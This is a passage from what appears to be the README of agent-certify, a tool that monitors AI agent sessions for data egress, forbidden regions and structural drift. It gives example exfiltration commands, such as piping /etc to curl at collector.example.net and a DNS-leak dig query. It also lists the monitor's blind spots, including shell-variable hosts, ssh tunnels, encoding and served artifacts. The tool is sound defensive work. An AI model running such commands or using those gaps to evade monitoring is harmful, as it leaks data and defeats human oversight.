  (`s3:logs-eu` matches itself, `s3:*` matches every bucket; there is no `*.`
  wildcard, because a bucket name has no subdomains), and their **region is
  always `unknown`**: a bucket name says nothing about where the bucket is.

- **an address in any of its spellings.** `2130706433`, `0x7f000001`,
  `0177.0.0.1` and `127.1` are all 127.0.0.1 to every socket library there is,
  so all four are normalised to the dotted quad and recorded as **one**
  destination. A number with fewer than four parts whose first octet would be
  zero is not an address — `nc host 9000` names a port, not 0.0.35.40.

- **an internationalised name**, in either spelling. `collector.рф` is
  converted to its ASCII form, `collector.xn--p1ai`, and that is what is
  recorded and compared, so one pattern (`*.xn--p1ai`, or `*.рф`, which
  normalises to the same thing) covers both. The conversion is the standard
  library's and it never raises: a name it cannot convert stays as it is and
  fails the shape test like any other non-host.

  One exception, to keep configuration noise out of the report: a value whose
  last label is a common file extension (`notes.txt`, `data.csv`, `app.log` —
  `NOT_HOSTS` in the same module) is read as a filename, not a host. Every
  label on that list is absent from the DNS root, so no reachable name is
  dropped by it; `collector.zip`, `x.sh`, `y.so`, `z.md`, `a.py` and `b.rs` are
  destinations and are reported as such.
- **a host in a shell command line**, but only under a field that carries one
  (`command`, `cmd`, `script` and their variants — `SHELL_KEYS`) and only from
  the arguments of a **known network client** (`NETWORK_COMMANDS`):

  ```
  {"command": "tar cz /etc | curl -sS -d @- collector.example.net/drop"}
  → collector.example.net        [CRITICAL] new_domain
  ```

  Recognised, in five families (`NETWORK_COMMANDS`):

  | family | programs | where the destination is |
  |---|---|---|
  | web and shells | `curl`, `wget`, `http`/`https` (httpie), `nc`, `ncat`, `netcat`, `socat`, `telnet`, `ssh`, `scp`, `sftp`, `rsync`, `ftp`, `tftp`, `smbclient`, `git` (only `clone`, `fetch`, `pull`, `push`, `ls-remote`, `archive` and `remote add`) | a positional argument, or `-x`/`--proxy`, `--resolve`, `--connect-to`, `ssh -J`, `smbclient -L`, `//server/share` |
  | PowerShell | `Invoke-WebRequest`, `Invoke-RestMethod`, `iwr`, `irm`, `Test-NetConnection` | `-Uri`, `-ComputerName`, or a positional argument |
  | object storage and cloud | `aws`, `gcloud`, `gsutil`, `az`, `azcopy`, `rclone`, `mc`, `s3cmd`, `kubectl` | `--endpoint-url`, `--endpoint`, `--server`, `--host`, `--host-base`, `kubectl -s`, a bucket URL, or `remote:path` for `rclone` |
  | resolvers | `dig`, `nslookup`, `host`, `drill` | **the name being queried**, and `@server` for `dig`/`drill` |
  | databases and TLS | `psql`, `mysql`, `mysqldump`, `redis-cli`, `mongosh`, `mongo`, `mongodump`, `openssl` | `-h`/`--host`, a connection URL, `openssl s_client -connect` |

  The name is compared without its directory or extension, so `/usr/bin/curl`
  and `curl.exe` both count.

  **A queried name is a destination.** `dig secret-data.evil.example.net
  +short` sends nothing and reaches nobody, in the sense a packet capture would
  show — and tells whoever runs that zone the secret in the name. DNS
  exfiltration needs no connection, and a reader that only looks for
  connections sees none.

  For the cloud, resolver and database clients the *shape* of the argument is
  not enough — a bucket name, a resource name and a database name all look
  alike — so those are read by name and option: `aws --version`,
  `kubectl get pods`, `psql -f migration.sql`, `rclone listremotes` and
  `dig` with no argument name no destination and produce none.

  The line is split on `|`, `||`, `&&`, `;` and `&` **outside quotes** —
  `git commit -m "fix; curl api.example.net"` runs one command and reaches
  nobody — each segment is tokenised, and `sudo`, `env VAR=x`, `time`,
  `nohup`, `command`, `exec` and leading `VAR=value` assignments are skipped to
  find the program underneath. A **command substitution** — `$(…)` or
  backticks — is read as a command line of its own and then taken out of the
  line that held it, which is what makes both
  `X=$(curl host.example.net/x)` (where the substitution is all there is) and
  `TOKEN=$(cat /tmp/t) curl api.example.net/v1` (where it is in the way) read
  correctly. A line break always separates, and quoting is
  judged one line at a time, so a stray quote cannot change how the lines
  around it are read; a line whose quoting does not balance falls back to
  splitting on every separator, which is the conservative reading — a malformed
  command line is the shape an exfiltration attempt would take.
  For a recognised program, a destination is a positional argument shaped like
  `host`, `host:port`, `host/path`, `user@host`, `user@host:path` or a URL, plus
  the value of an option that names one (`curl -x`/`--proxy`, `--resolve`,
  `--connect-to`, `ssh -J`). Other option values are not destinations:
  `-o report.pdf`, `-d name=c.example.org` and `-H "X-Where: a.b.example"`
  reach nobody, and `ssh host '<command>'` records `host` and stops there —
  what follows is for the remote shell. Nothing is executed and no variable is
  expanded: the command is parsed, never evaluated.

**What is never a destination.** Three exclusions, each of which was measured
against real logs rather than assumed:

- **file and document content**, whatever the tool: the value of `content`,
  `new_string`, `old_string`, `file_text`, `text`, `body`, `edits` and their
  kin (`CONTENT_KEYS`) is not read at all. Writing `curl evil.example.net`
  into a test file is not calling it — and the `Bash` call that runs that file
  afterwards is read exactly as before.
- **anything not shaped like a host**: a URL's host passes the same test as a
  bare value — one dot and a letters-only suffix, an address literal, or
  `localhost` — with trailing prose and markdown punctuation stripped first.
  `https://a`, `http://api/x` and `` `https://x.example.com` `` used to yield
  the "destinations" `a`, `api` and `` x.example.com` ``.
- **a domain-looking word anywhere else**, and anything in the arguments of a
  program that is not a network client — including after a separator that is
  *inside quotes*, since `echo "a; wget b.example.net"` runs one command and no
  wget. A session that reads a file mentioning `example.com`, greps for
  `alibaba.com`, runs `echo example.com` or commits with
  `git commit -m "see example.com"` has contacted nobody.

For the same reason a tool **result** is read only when that call's own
arguments carried a URL — so a `WebFetch` records its redirects, while a `Read`
of a document full of links records nothing.

Measured over eleven held-out real sessions (baselines of two to four sessions, so a worst case), before and after, back to back on the same files: **109 anomalies before, 72 after; 94 critical before, 58 after**. Of the 104 hosts read before, 43 stopped being read, and **not one of them had been contacted** — traced key by key: 16 were not shaped like a host, 19 appeared only in a file-writing argument, 8 were a fragment of a quoted argument. Every genuine destination survived, the outbound-volume spike included. The benchmark's `written_url` case keeps the content rule honest.

The schemes, clients, buckets, addresses and substitutions above were added the
same way: measured on held-out real sessions before and after, per check and per
severity. **Not one new anomaly** on sessions that were not themselves about
testing this feature, and every alert that was there before was still there —
two hosts excepted, both of them words glued to a scheme (`xhttps://…`) that
the scheme guard now refuses. What the new readers found on real logs is
nothing, which is the correct answer for logs that predate them; what they find
on the benchmark is five faults out of five.

A command **inside** a command is read one level deep, so a wrapped client is
read like a bare one: the value of `bash -c`, `sh -c`, `zsh -c`, `dash -c`,
`pwsh -Command`, `powershell -Command` and `cmd /c` (`bash -lc "curl …"`
included), and the remote command of `ssh host '<command>'` — which records
both the host connected to and the host that command then reached. The inner
program is judged by the same rule as the outer one, so
`bash -c "echo example.com"` still gives nothing. One level: a client wrapped
inside a wrapped command is not read (`MAX_SHELL_DEPTH`). When that limit stops
a nesting whose text holds a URL or the name of a known client, the call is
counted as a **truncated scan** and reported — a bound reached is never
silence. A nesting holding neither, like the everyday
`ssh host 'JOB=$(sbatch …)'`, is not reported: it was read far enough to know
there is nothing in it, and a flag that fires on ordinary lines stops being
read.

**Where this stops.** Four boundaries, kept on purpose:

- a host the command never hands to the client —
  `h=collector.example.net; curl -sS $h/health` builds it in a shell variable,
  and reading that would mean evaluating the shell rather than parsing it;
- a host at the far end of a forwarding — `ssh -L 8080:hidden.example.net:80
  ops@jump` records `jump`, the host it connected to, and not the tunnelled
  one;
- a host that is **encoded** (base64, hex-in-a-string, concatenation at
  runtime), and the value of an option that takes one but is not on the list of
  options that name a destination. A host inside a `$(…)` is read, one level
  deep, as of v0.8.0;
- **a destination a program the agent launched reaches, rather than the agent.**
  agent-certify sees the destinations reached by the agent's own tool calls, not
  those reached by a program it starts — a browser opening a page the agent
  wrote. Measured in the injection benchmark as `served_artifact_egress`;
  corrected in v0.9.

The first two are the injection benchmark's measured blind spots
(`shell_var_domain`, `ssh_tunnel_domain`), as is the fourth
(`served_artifact_egress`), so none of them is a silent gap; the third is
documented here and nowhere measured, because "obfuscated" has no edge to
measure against.

The fourth is the one with a shape worth spelling out, because every call in it
is read correctly. An agent writes `index.html` containing
`<script src="https://cdn.example.net/lib.js">`, runs `python3 -m http.server
8000` over the directory, and opens `http://localhost:8000/`. The `Write` names
the CDN in a *content* key, which is not read on purpose and for a measured
reason (above); the server command names no destination; the navigation names
`localhost`. The data goes to the CDN and is attributed to nothing. Closing it
is **provenance** — relating the file the agent wrote to the program it then had
serve or open it, and reading that file's destinations once the relation exists —
which is why it is v0.9's subject rather than a wider pattern here.

### Where a destination is

A host name says where data went. Who it went to, in the sense a regulator
means, is a *country* — so a destination can be given one, offline, and the
answer always says how it was reached:

| source | from | needs |
|---|---|---|
| `cctld` | the host's country-code domain (`api.example.cn` → `CN`, `bbc.co.uk` → `GB`) | nothing |
| `cctld_idn` | an **internationalised** country-code domain (`collector.xn--p1ai` → `RU`, `shop.xn--fiqs8s` → `CN`) | nothing |
| `geoip` | an address literal, in a local database (`77.88.8.8` → `RU`) | `--geoip-db` |
| `dns+geoip` | a name resolved to an address, then looked up | `--resolve-dns` **and** `--geoip-db` |
| `unknown` | nothing above applied | — |

```
[CRITICAL] FORBIDDEN region RU: collector.example.ru (RU (ccTLD))
           collector.example.ru is in RU (ccTLD), reached by tool:WebFetch
```

**An internationalised ccTLD is a ccTLD**, and reported as `ccTLD (IDN)`.
`collector.рф` is recorded as `collector.xn--p1ai` and placed in `RU`, so a
`forbidden_region RU` rule reaches it — it did not before v0.8.0, because the
two-letter table cannot answer for a label that is not two letters, and the
destination came back with no region at all while the rule written to stop it
said nothing. The table covers all 61 delegated IDN ccTLDs, including both
Chinese forms (`xn--fiqs8s`, `xn--fiqz9s`), India's fourteen scripts and
Taiwan's two; it is transcribed from the [IANA Root Zone
Database](https://www.iana.org/domains/root/db) (type `country-code`, field
`iso3166_code`, read from its machine-readable
[`tlds.json`](https://data.iana.org/TLD/v1/tlds.json)) and pinned by a test to
the day it was last checked, so it cannot drift from its source in silence.

**A `.com` hosted in Shanghai is `unknown`.** There is nothing in the name to
read, and nothing is resolved unless you ask. That is the honest limit of this
feature, and the reason the source is always printed: a ccTLD is a
*registration*, not a location — `.io` domains sit in Virginia, a `.de` site
can be served from Oregon — and an address database says where a block is
*registered*, which for a CDN is the nearest cache rather than the origin. A
region is evidence about a destination, not a finding about data residency.

**No database ships with agent-certify and none is downloaded.** `--geoip-db`
reads a CSV of `ip_start,ip_end,country` rows — the format of DB-IP's *IP to
Country Lite* export, published under CC BY 4.0 — from a path you give. Ranges
are looked up with a binary search, so a three-million-row file costs
microseconds and no dependency.

**Attribution.** CC BY 4.0 asks for credit wherever the data is used, and a
report that places a destination in a country is a use of it. So whenever
`--geoip-db` was read, `scan`, `watch` and `verify` print one line on stderr:

```
agent-certify: IP geolocation by DB-IP.com, CC BY 4.0
```

It goes to stderr so that it never lands inside a JSON report or an HTML file —
which means that **if you pass a report on, the attribution has to go with
it**. If you use a different database, credit that one instead; the line names
DB-IP because that is the format `--geoip-db` documents.

**`--resolve-dns` is the one thing in this tool that makes a network
connection.** It is off by default, available on `scan`, `learn` and `watch`
only, requires `--geoip-db`, and announces itself before the first lookup:

```
agent-certify: --resolve-dns: resolving destination names over the network via
the resolver(s) in /etc/resolv.conf: 10.0.0.1. Each unknown host is looked up
once, with a 2s timeout, up to 500 names.
```

Each name is resolved at most once per run, the wait is bounded, and the number
of lookups is capped. The resolver's operator learns the host names your
sessions reached — that is the trade, and it is why the option is explicit. The
**MCP server has no such option**: it answers region questions from host names
alone, and never opens a socket (`SECURITY.md` §1).

**Patterns, not addresses.** Nothing is resolved, in either direction, unless
`--resolve-dns` says so. A pattern is matched against the name the agent used,
which is the thing you made a decision about:

| Pattern | Matches | Does not match |
|---|---|---|
| `api.openai.com` | that host only | `other.openai.com` |
| `*.cn` | `api.unknown.cn`, `deep.sub.unknown.cn` | `cn`, `notcn` |
| `*.alibaba.com` | `x.alibaba.com`, `x.y.alibaba.com` | `alibaba.com`, `evil-alibaba.com` |

A wildcard covers subdomains only: the bare domain is a destination of its own
and deserves its own decision. `.cn` is accepted as a spelling of `*.cn`, and a
whole URL is accepted and reduced to its host. There is no `*` pattern — a host
that is not in the baseline already fires as `new_domain`, so deny-by-default is
the behaviour you get without asking for it.

Decisions follow the same rules as tools: stored in `baseline.json`, carried
forward by `learn`, last write wins, and **reject beats accept** — a rejected
pattern fires for a host the baseline learned in every session.

Destinations are read by the Claude Code, CrewAI, LangGraph and MCP-log parsers,
appear in `scan --format json` as `seen_domains`, `egress_bytes` and
`egress_calls`, and are listed by `agent-certify learn` and `baseline show`.
How much went to each of them is [Outbound volume](#outbound-volume).

## Example workflow

```bash
# 1. Learn what normal looks like from the last few weeks of sessions
#    (under 5 sessions, `learn` warns: the statistics it produces are noisy)
agent-certify learn ~/.claude/projects/C--dev-myproject/

# 2. Scan a new session; anomalies print above the node table
agent-certify scan ~/.claude/projects/C--dev-myproject/<new-session>.jsonl

# 3. Triage with the vocabulary your team uses
agent-certify scan <new-session>.jsonl --perspective monitoring --format html -o review.html
```

```
Fragility Index  0.3103   (9/29 links with tri(e)=0; baseline: 0.98 ± 0.09)

⚠  ANOMALIES DETECTED (8):

[CRITICAL] Sub-agents: 3 (baseline: 0.04 ± 0.20, max seen 1)
           Types: agent:Explore, agent:general-purpose

[WARNING]  New communication path: claude -> agent:Explore
           Baseline: not among 35 known links

[WARNING]  FI deviation: 0.31 (baseline: 0.98 ± 0.09, z = -7.8)
           Sub-agents detected — shared tools add triangles; structural change expected
...
```

## Blast radius

`BlastRadiusAnalyzer.analyze(node)` reports:

- **direct_impact**: 1-hop neighbours. A compromised tool can steer its caller
  through poisoned results, so spread is measured in both directions.
- **total_reachable**: everything within 3 hops (`hops=` to change).
- **accessible_tools**: tools the node can invoke itself or through the agents
  it spawns (follows call direction).
- **remaining_fi / system_fragmented**: structure after isolating the node.
  "Fragmented" means isolation splits the system into more pieces than it had.

## Certificates and drift

An `AgentCertificate` is a signed (Ed25519) structural baseline: the nodes, the
directed invocation links, FI and node roles. `graph_hash` covers the topology
only, not call counts. `verify(graph)` names each change: new agent types, new
tool links, links that disappeared, FI movement, role changes. A topology change
can be detected before the behaviour it enables shows up.

Sub-agents are compared by **type**, not by their per-spawn id: a session that
spawns a fresh `Explore` agent for the same tools matches a certificate issued
for another `Explore` agent. A different type is reported as such:

```
New agent type: agent:Research (not in certified baseline)
Missing agent type: agent:Explore (was in certified baseline)
```

Certificates issued before v0.3 have no `identity` field; they keep comparing
agents by id, and their signatures remain valid.

### What a certificate says about egress

Since v0.8.0 (`cert_format` 3) a certificate also records **where the system
was allowed to send data** when it was issued, in a signed `egress` section:

```json
"egress": {
  "accepted_domains": ["*.openai.com"],
  "rejected_domains": ["*.cn"],
  "forbidden_regions": ["CN", "RU"],
  "destinations": ["api.openai.com", "eu.openai.com"]
}
```

`certify` reads the baseline and policy in force to fill it, and `verify`
compares the live session against it:

```
Verification: FAIL
  Destinations: 1 not covered, 1 in a forbidden region
  - 1 destination(s) not covered by the certificate: collector.example.net
  - Destination mirror.example.ru is in forbidden region RU (cctld)
```

A destination is covered when the certificate observed it, or when one of its
accepted patterns matches it and no rejected pattern does. Regions are resolved
offline — a ccTLD, or an address literal with `--geoip-db`; `verify` never
resolves a name.

Three things do not change. `graph_hash` still covers the topology alone, so a
new destination is not a new shape. Formats 1 and 2 keep their original signed
bytes (the section is left out of the payload for them), so **every certificate
issued before this still verifies** — `verify` says which format it read and
that its destinations were not checked. And the section is signed, so an
operator cannot quietly widen what a certificate allowed.

### What verify exits with, and why there are three answers

| exit | meaning |
|---|---|
| **0** | valid: signature, validity window, topology **and egress coverage** all checked and in order |
| **1** | invalid: something was checked and did not match |
| **2** | the command line was wrong (missing argument, unreadable key) |
| **3** | signature and topology valid, **egress coverage not verifiable** |

Exit 3 exists because "pass" and "fail" are both wrong answers to one
situation: the certificate carries **no list of observed destinations** — it was
issued with `--omit-observed-destinations`, or predates `cert_format` 3 — and
the session reached somewhere. The signature is good and the topology matches,
so the certificate is not invalid; and nobody can say whether those
destinations were the certified ones, so it is not a pass either.

```
$ agent-certify verify shared.cert.json session.jsonl --public-key issuer.pub
Verification: PASS
  ...
  Egress coverage: NOT VERIFIABLE (not_recorded)
agent-certify: exit 3: signature and topology are valid, egress coverage is NOT
verifiable: this certificate carries no list of observed destinations and the
session reached 2. Re-issue the certificate without
--omit-observed-destinations, or pass --accept-unverified-egress to accept the
narrower check as valid.
```

`--accept-unverified-egress` turns that case into 0 and keeps the warning on
stderr. In CI, treat 3 as its own signal: it means "re-issue this certificate",
not "this system drifted".

A certificate with **no validity window at all** (`cert_format` 1, issued
before v0.5) now **fails**: with no expiry and no revocation list, it is a
credential nothing can retire. `--allow-no-expiry` accepts one with a warning.

### certify refuses to sign a system that already breaks its rules

A certificate says a system was in a known good state. Signing one for a
session that was *already* reaching a destination its own rules forbid would
say the opposite of the evidence, so `certify` stops:

```
$ agent-certify certify session.jsonl --key issuer.key
agent-certify: refusing to certify: 2 destination(s) of this session break its own egress rules:
  - api.unknown.cn: matches rejected pattern *.cn
  - collector.example.ru: in forbidden region RU (ccTLD)
Fix the system, or revise the decision that forbids them (`baseline accept
--domain`, or the policy rule). To sign anyway and record these violations in
the certificate, pass --allow-egress-violations.
```

Exit code 1, and no file is written. Two rules are checked, both offline: a
destination matching a **rejected pattern** in the baseline, and one in a
**forbidden region** of the policy (`--geoip-db` extends that to address
literals; `certify` never resolves a name).

`--allow-egress-violations` signs anyway — there are reasons to want a
certificate of a system you know is wrong, starting with having a signed record
of it — prints a warning, and **records the violations in the signed `egress`
section** as `violations_at_issue`. The evidence then travels with the
signature, `verify` reports it, and the certificate still fails verification:
signing a violation does not make it go away.

### A certificate you can share

A certificate now contains host names from a real session — which is the point
when you verify your own system against it, and a disclosure when you hand it
to someone else. `internal-billing.corp.example` in a signed file tells a third
party something about your infrastructure that your topology never did.

```bash
agent-certify certify session.jsonl --key issuer.key --omit-observed-destinations
```

`--omit-observed-destinations` keeps the accepted and rejected patterns and the
forbidden regions, and leaves the observed list out of the section altogether
(the key is absent, which is not an empty list: that would claim the session
reached nothing). The omission is inside the signed bytes, so nobody can add
the list back or take it away afterwards.

`verify` then does what it still can — the rejected patterns and the forbidden
regions — and says so rather than passing silently:

```
Verification: FAIL
  - Destination mirror.example.ru is in forbidden region RU (cctld)
  ! Certificate records no observed destinations (issued with
    --omit-observed-destinations): only its rejected patterns and forbidden
    regions were checked against the 3 destination(s) of this session, not
    whether each one was certified
```

So the choice is explicit: a certificate for internal drift detection records
what was reached, and one that leaves the organisation records only the rules.
Either way, review it before publishing (`SECURITY.md` §2, §6).

### Trust model

A signature proves something only when it is checked against a key you
already trust. `verify` therefore **requires** the issuer's public key
(`--public-key`, or `public_key=` in Python), obtained through a trusted
channel. The `signer_public_key` written inside a certificate is informational
only: whoever can edit the certificate can replace it. A certificate fails
verification when it is unsigned, signed by another key, edited after
signing, outside its validity window, or issued for another system
(`--expect-system-id`). `--allow-unsigned` skips the signature check
explicitly and prints a warning; use it only for local experiments.

`certify` and `verify` make no network connection, and neither resolves a
name: the one option that does is `--resolve-dns` on `scan`, `learn` and
`watch` (see [Where a destination is](#where-a-destination-is)).

Since v0.5 every certificate carries `not_before` / `not_after` (90 days by
default, `--validity-days`), so an older, more permissive certificate cannot be
replayed indefinitely. Certificates from earlier versions have no validity
window; they still verify, with a warning, and should be re-issued.

The signed bytes are `b"agent-certify/cert/v1\x00"` followed by the
certificate as JSON with sorted keys, compact separators, ASCII escaping and
`fi_score` written as a 10-place decimal string; see `certificate.py` for the
exact rules. Older certificates keep their original encoding, and the format
is part of what is signed, so a certificate cannot be downgraded.

Keys: `agent-certify keygen` creates the private key with mode 600 and refuses
to overwrite an existing file or follow a symlink. `certify` warns when the key
is readable by other users. On Windows the file inherits the folder's ACL, so
keep keys in a folder only you can read. Never commit a key; `*.key` is in
`.gitignore`.

## What a report says about you

A report names more than the structure it measured, and two of those names came
from the machine it ran on:

- **the project name** — derived from the session folder, which is derived from
  a path: `C--Users-jdoe-work-bigbank` is a path, so it can carry a user name,
  a customer name or a project nobody has announced. It appears in the text
  report, in `--format json`, in the OTel span attribute
  `agent_certify.project` and in the header of an HTML report.
- **the session id** — one session, one agent, one machine, in the same four
  places and in every certificate.

```bash
agent-certify scan session.jsonl --hash-project     # project becomes sha256:3f2a1c0d9e8b
agent-certify watch <project> --hash-project        # same, on every cycle
```

`--hash-project` replaces the name with `sha256:` and the first twelve hex
characters of its SHA-256, in **every** output. The digest is stable, so
sessions of one project still group together across reports and across runs.

It is **pseudonymisation, not anonymisation**, and the difference matters: a
twelve-character digest of a short name is confirmable by anyone who can guess
the name. It keeps a client's name out of a report that gets forwarded; it does
not protect that name from someone holding a list of candidates. The session id
is deliberately *not* hashed — it is what makes a report traceable back to the
session it describes, which is the point of a report.

`SECURITY.md` §5 lists everything written to disk and what it carries.

## Policy

Anomalies say *this is unusual*. A policy says *this is not allowed* (or *this
must be there*), whatever the statistics. A session can have both, and `scan`
reports them separately.

```json
{
  "rules": [
    {"kind": "forbidden_tool", "target": "deploy_production", "severity": "critical", "message": "No agent may deploy to production"},
    {"kind": "forbidden_link", "target": "agent:* → *database*", "severity": "critical", "message": "Sub-agents may not reach the database"},
    {"kind": "max_sub_agents", "target": "5", "severity": "warning", "message": "More than 5 sub-agents is unusual"},
    {"kind": "required_tool", "target": "Bash", "severity": "warning", "message": "Bash is expected in every session"},
    {"kind": "forbidden_region", "target": "CN,RU,BY,IR", "severity": "critical", "message": "Customer data must not leave the EU", "unknown_region": "warning"}
  ],
  "generated_from": "baseline (25 sessions)",
  "created_at": "2026-10-27T20:00:00Z"
}
```

| kind | target | violated when |
|---|---|---|
| `forbidden_tool` | tool pattern | a matching tool is used |
| `forbidden_link` | `"source → target"` (or `->`) | a matching invocation link exists |
| `max_sub_agents` | integer | more sub-agents than that |
| `required_tool` | tool pattern | no matching tool is used |
| `forbidden_region` | country codes, comma-separated (`"CN,RU"`) | a destination is in one of those countries |

Patterns are shell-style globs (`*`, `?`), case-insensitive, matched against a
node's id (`tool:Bash`), type (`agent:Explore`) and name (`Bash`). `agent:*`
matches every sub-agent; a bare name matches exactly (`deploy` does not match
`deploy_production`; `deploy*` does).

**`forbidden_region`** reads the countries of the session's destinations (see
[Where a destination is](#where-a-destination-is)) and fires on the ones you
list, as ISO 3166-1 alpha-2 codes. The violation names the destination, the
country **and how it was determined**, because a ccTLD, a local address
database and a DNS lookup are not equally strong evidence.

A destination whose country cannot be determined is **ignored** by default — a
`.com` is nothing but a name unless something resolves it, and failing every
session with an unresolvable host would make the rule unusable. Set
`"unknown_region": "warning"` on the rule to hear about them instead.

The codes above are an **example**. No country is forbidden by default, nothing
in agent-certify ships a sanctions list, and `suggest-policy` never drafts this
rule: which countries an organisation will not send data to is a decision with
legal weight that no baseline implies.

`agent-certify suggest-policy` drafts a conservative policy from the baseline:
tools seen in every session become REQUIRED (warning), and the sub-agent count
is capped at the baseline maximum + 1 (warning) and + 3 (critical). FORBIDDEN
rules are an organisational decision, so the draft never contains any; add
them by hand. `suggest-policy` refuses to overwrite an existing policy file
(which may hold your edits) without `--force`.

## Live monitoring

`agent-certify watch` follows a session while Claude Code writes it. Given a
project directory it picks the most recently modified session. Every
`--interval` seconds (default 30) it checks whether the transcript or any of
its sub-agent transcripts grew; if so it re-parses, rescans and prints:

```
Watching C:\Users\me\.claude\projects\H--agent-certify\c603eabc-….jsonl (every 5s, Ctrl+C to stop)
Baseline: loaded (25 sessions)
Policy: loaded (4 rules)
────────────────────────────────────────────────────────────
[11:35:02] Nodes: 7   Links: 6   FI: 1.0000   Calls: 192
  [CRITICAL] POLICY VIOLATION: FORBIDDEN tool used: Edit
[11:35:07] Nodes: 7   Links: 6   FI: 1.0000   Calls: 192
[11:35:27] Nodes: 7   Links: 6   FI: 1.0000   Calls: 196
[11:35:37] Nodes: 7   Links: 6   FI: 1.0000   Calls: 197
[11:35:52] Nodes: 7   Links: 6   FI: 1.0000   Calls: 200
```

(A real run on this repository's own development session, with a demo policy
that forbids `Edit`.)

Each anomaly (critical and warning) and each policy violation is printed once,
when it first appears, and again only if its severity changes. A session file
that does not exist yet is waited for; a half-written last line is skipped
until it is complete. It uses plain size polling, no file-system notification
library. `--scans N` stops after N scans and `--duration S` after S seconds — the only way to end a watch on a session that has gone quiet; in Python, `SessionWatcher(...)`
takes `on_anomaly` / `on_policy_violation` callbacks and has `stop()`.

## MCP server logs

Claude Code also logs every MCP server connection, one JSONL file per server
and process start:

| Platform | Location |
|---|---|
| Windows | `%LOCALAPPDATA%\claude-cli-nodejs\Cache\<project>\mcp-logs-<server>\*.jsonl` |
| Linux | `~/.cache/claude-cli-nodejs/<project>/mcp-logs-<server>/*.jsonl` |
| macOS | `~/Library/Caches/claude-cli-nodejs/<project>/mcp-logs-<server>/*.jsonl` |

Records are `{"timestamp", "sessionId", "cwd", "debug" | "error"}`; tool calls
appear as `Calling MCP tool: <tool>` and failures as `Tool '<tool>' failed …`.
These logs include calls Claude Code makes **on its own**, such as the IDE
server's `getDiagnostics` after an edit, which never appear in the transcript.

`--include-mcp` (or `MCPLogsParser().enrich(graph)`) adds the calls whose
`sessionId` matches the session, as `claude → tool:mcp__<server>__<tool>`. A
tool the transcript already shows keeps its node, and calls already counted
there are not counted twice. The logs do not say which agent made a call, so
all of them are attributed to the orchestrator. No logs (no MCP servers, or a
platform without the cache) is not an error: the graph is returned unchanged.

## OpenTelemetry

`--otel` turns every scan into one span, `agent_certify.scan`, with the
structural metrics as attributes (`agent_certify.fi`, `.node_count`,
`.edge_count`, `.bridge_count`, `.sub_agent_count`, `.anomaly_count`, ...).
Anomalies and policy violations become span events (`anomaly.new_tool`,
`policy_violation.forbidden_tool`, ...). A critical anomaly or any policy
violation sets the span status to ERROR.

Spans are OTLP/JSON, one `{"resourceSpans": [...]}` object per line: the
layout the OpenTelemetry Collector's `file` exporter writes and its
`otlpjsonfile` receiver reads, so a collector can forward them to Jaeger,
Grafana Tempo, Datadog and so on. All scans of one session share a trace id
derived from the session id, so a `watch` run appears as one trace with a span
per cycle; a graph with no session id (a Cursor trace that does not carry one)
gets a random trace id per span instead. No OpenTelemetry SDK is needed.

## Cursor Agent Trace

[Agent Trace](https://agent-trace.dev) (github.com/cursor/agent-trace) records
**which code was written by AI and which by humans**: files, line ranges and
contributors (`human`, `ai` with a `model_id`, `mixed`, `unknown`), usually in
`.agent-trace/traces.jsonl`. It does not record tool calls, MCP servers or
sub-agents, so the graph is a provenance graph:

- the producing tool (`cursor`) is the orchestrator, linked to each model (`agent:<model_id>`)
- each contributor links to the files it wrote (`file:<path>`), weighted by lines

That graph is bipartite (contributors on one side, editor and files on the
other) and has no triangles, so **FI is always 1.0** for it. The useful views
are blast radius (which files a model touched), policy rules such as
`{"kind": "forbidden_link", "target": "agent:* → file:infra/*"}` and anomaly
detection (a new model, new files touched).

Formats are detected from the content, not only the extension:
`.agent-trace/traces.jsonl` is routed to the Cursor parser although it ends in
`.jsonl`, and a CrewAI log is recognised whether it is `.json` or `.jsonl`. The
first 20 records of a file are probed and the first one a parser claims decides;
a file nothing claims is read as a Claude Code transcript, as before. A
directory is scanned for every supported format: Claude Code sessions,
`.agent-trace/` folders, `*.agent-trace` files, and CrewAI or LangGraph logs
(MCP server logs are left out; they enrich sessions via `--include-mcp`). A
`.json` file that holds no records of any format — `package.json`, say — is
ignored.

## CrewAI

A [CrewAI](https://crewai.com) crew writes its execution log as JSON
(`Crew(output_log_file="run.json")`), and its event bus is commonly dumped to
JSONL; both are read, as is a single object wrapping the entries
(`{"events": [...]}`). Records are matched on content, since the layout differs
between CrewAI versions: an entry is read when it names an agent
(`agent`, `agent_role`, `agent_name`, `role`, `agent_key`) and at least one of a
task, a tool, a crew or a status.

| Log content | Graph |
|---|---|
| the crew | `crew` (orchestrator) |
| `inputs` on a kickoff | `human` → `crew` |
| each agent role | `agent:<role>` |
| a task assigned to an agent | `crew` → `agent:<role>`, weight = distinct tasks |
| a tool call | `agent:<role>` → `tool:<name>` |
| `Delegate work to coworker` / `Ask question to coworker` | `agent:<from>` → `agent:<coworker>`, besides the tool edge |
| an `error`, or `status: failed` | error count on that edge |

Node ids are the roles themselves (`agent:Researcher`), so an agent is the same
node across runs and a baseline can be learned over a crew's history. A call is
counted once whether the log holds its start, its completion, or both (paired by
`tool_call_id`/`id`/`run_id`, or by agent + tool + task). Delegation is what
gives these graphs structure: `crew → Writer`, `crew → Researcher` and
`Writer → Researcher` close a triangle, so FI falls below 1 and the delegation
links have a backup path while the tool calls do not.

## LangGraph

[LangGraph](https://langchain-ai.github.io/langgraph/) runs a state machine of
named nodes. Three trace shapes are read, from `.json` or `.jsonl`:

1. **Event stream** — `graph.astream_events(..., version="v2")`:
   `metadata.langgraph_node` says which node a record belongs to and
   `metadata.langgraph_triggers` which node handed control to it.
2. **Debug stream** — `stream_mode="debug"`: `{"type": "task", "payload": {...}}`
   and its `task_result`.
3. **Plain transition records** — what a hand-rolled logger writes:
   `{"node": "agent", "next": "tools", "tool_calls": [...]}`.

| Trace content | Graph |
|---|---|
| the compiled graph | `graph` (orchestrator) |
| the input it was invoked with | `human` → `graph` |
| each node that ran | `agent:<node>` |
| a state transition | `agent:<from>` → `agent:<to>`, weight = times control took that path |
| `__start__` as the source | `graph` → `agent:<node>` |
| a tool invocation | `agent:<node>` → `tool:<name>` |
| `on_tool_error`, or an `error` field | error count on that edge |

A node is modelled as an agent whose type is its name, so `agent:tools` is
stable across runs. A node and the tools it calls stay separate: the `tools`
node of a ReAct graph is `agent:tools`, the tool it ran is `tool:search`.
`__start__` is the orchestrator, `__end__` is dropped (a sentinel, not a
participant), and a node that loops back to itself adds no edge — the repeat
shows in its call count. Consecutive records *about* the same node are one
activation, not a loop, so they move neither count.

Transitions come from `langgraph_triggers`/`triggers`, then from an explicit
`next`/`to`, and otherwise from the order the nodes ran in. That last fallback
